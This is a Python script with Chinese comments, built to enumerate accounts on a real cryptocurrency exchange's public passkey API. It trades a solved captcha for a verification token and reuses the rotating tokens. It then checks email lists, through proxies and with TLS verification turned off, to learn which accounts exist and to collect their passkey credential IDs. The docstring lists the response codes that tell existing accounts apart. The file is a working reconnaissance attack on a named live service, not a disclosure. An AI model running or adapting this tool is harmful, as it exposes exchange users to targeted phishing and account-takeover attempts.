#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
Bitunix auth-web 公共 passkey 接口 —— 匿名账号存在性 + passkey credentialId 枚举
目标: https://api.bitunix.com/auth-web/api/public/passkey/authentication/info-by-account

原理
----
info-by-account 只校验请求头 Pic-Verify-Token，不校验任何登录会话/Cookie。
该令牌由 /auth-web/api/public/auth/pic-verify 用 GeeTest v4 四元组换取
(verifyScene=third_auth)，令牌在响应体 data；每次成功调用都在响应头轮换续链，
业务失败(10016)不消费令牌。

判据
----
存在且已开 passkey : code=0, data.isOpenPasskey=true, allowCredentials[0].id 有值
存在未开 passkey   : code=0, data.isOpenPasskey=false
不存在             : code=10016 "User does not exist"
无令牌(基线)       : 103001
随机令牌(基线)     : 10147
伪造 assertion 登录: 102017 "Passkey verification failed"(验签有效，拿不到会话)

前置
----
1) api.bitunix.com 可达；零账号/零 Cookie。
2) 一枚 GeeTest v4 四元组 (captcha_id a66ca6079e639c860d322fbf96ebcccb)。
   tuple.json 形如:
   {"lot_number":"...","captcha_output":"...","pass_token":"...","gen_time":"..."}
3) 本机有 TUN/全局代理时 trust_env=False + 显式 proxies；verify=False；逐发 >=3.5s。

用法
----
python bitunix_passkey_anon_enum.py --tuple tuple.json --email a@b.com
python bitunix_passkey_anon_enum.py --tuple tuple.json --emails mails.txt --proxy http://127.0.0.1:21103
"""
import argparse
import json
import sys
import time

import requests

BASE = "https://api.bitunix.com"
PIC_VERIFY = BASE + "/auth-web/api/public/auth/pic-verify"
INFO = BASE + "/auth-web/api/public/passkey/authentication/info-by-account"

DELAY = 3.5


def new_session(proxy=None):
    s = requests.Session()
    s.trust_env = False
    s.verify = False
    if proxy:
        s.proxies = {"http": proxy, "https": proxy}
    return s


def get_pic_token(s, tuple_path):
    """一次图验换 32hex Pic-Verify-Token（在响应体 data）"""
    with open(tuple_path, "r", encoding="utf-8") as f:
        t = json.load(f)
    body = {
        "verifyScene": "third_auth",          # 必须是 third_auth
        "lotNumber": t["lot_number"],
        "captchaOutput": t["captcha_output"],
        "passToken": t["pass_token"],
        "genTime": t["gen_time"],
    }
    r = s.post(PIC_VERIFY, json=body, timeout=20)
    print("[pic-verify] HTTP %s len=%s body=%s" % (r.status_code, len(r.content), r.text[:200]))
    j = r.json()
    if str(j.get("code")) != "0" or not j.get("data"):
        raise SystemExit("[-] 图验令牌获取失败: %s" % r.text[:300])
    return j["data"]


def rotated_token(r):
    """服务端每次成功调用在响应头轮换新令牌，取不到就沿用旧的"""
    for k, v in r.headers.items():
        if k.lower() == "pic-verify-token" and v:
            return v
    return None


def info_by_account(s, token, email):
    r = s.post(
        INFO,
        headers={"Pic-Verify-Token": token, "UUID-CU": "none",
                 "Content-Type": "application/json"},
        json={"loginType": "email", "email": email},
        timeout=20,
    )
    nxt = rotated_token(r)
    try:
        j = r.json()
    except Exception:
        print("[-] 非 JSON 响应(疑似代理/WAF 页): %s" % r.text[:200])
        return None, nxt

    code = str(j.get("code"))
    if code == "0":
        data = j.get("data") or {}
        pub = ((data.get("authenticationOptions") or {}).get("publicKey") or {})
        creds = pub.get("allowCredentials") or []
        cred = creds[0].get("id") if creds else None
        if data.get("isOpenPasskey") and cred:
            verdict = "exists_passkey"
        elif not data.get("isOpenPasskey"):
            verdict = "exists_no_passkey"
        else:
            verdict = "exists_passkey_no_cred"
        print("[+] %-24s %-18s isOpenPasskey=%s credentialId=%s challenge=%s" %
              (email, verdict, data.get("isOpenPasskey"), cred, (pub.get("challenge") or "")[:16]))
        return {"email": email, "verdict": verdict,
                "credentialId": cred, "challenge": pub.get("challenge"),
                "rotated_token": nxt, "raw": j}, nxt
    if code == "10016":
        print("[-] %-24s not_exists (10016 User does not exist)" % email)
        return {"email": email, "verdict": "not_exists", "raw": j}, nxt
    print("[?] %-24s code=%s msg=%s" % (email, code, j.get("msg")))
    return {"email": email, "verdict": "other", "code": code, "raw": j}, nxt


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--tuple", required=True, help="GeeTest v4 四元组 json")
    ap.add_argument("--email", help="单账号")
    ap.add_argument("--emails", help="邮箱列表文件（每行一个）")
    ap.add_argument("--proxy", help="如 http://127.0.0.1:21103")
    ap.add_argument("--delay", type=float, default=DELAY)
    ap.add_argument("--out", default="bitunix_passkey_enum_results.jsonl")
    a = ap.parse_args()

    targets = []
    if a.email:
        targets.append(a.email.strip())
    if a.emails:
        with open(a.emails, "r", encoding="utf-8") as f:
            targets += [x.strip() for x in f if x.strip()]
    if not targets:
        raise SystemExit("need --email or --emails")

    s = new_session(a.proxy)
    token = get_pic_token(s, a.tuple)
    print("[+] Pic-Verify-Token = %s" % token)

    out = open(a.out, "w", encoding="utf-8")
    for i, email in enumerate(targets):
        rec, nxt = info_by_account(s, token, email)
        if nxt:
            token = nxt
        if rec is not None:
            out.write(json.dumps(rec, ensure_ascii=False) + "\n")
            out.flush()
        if i != len(targets) - 1:
            time.sleep(a.delay)
    out.close()
    print("[+] results -> %s" % a.out)


if __name__ == "__main__":
    main()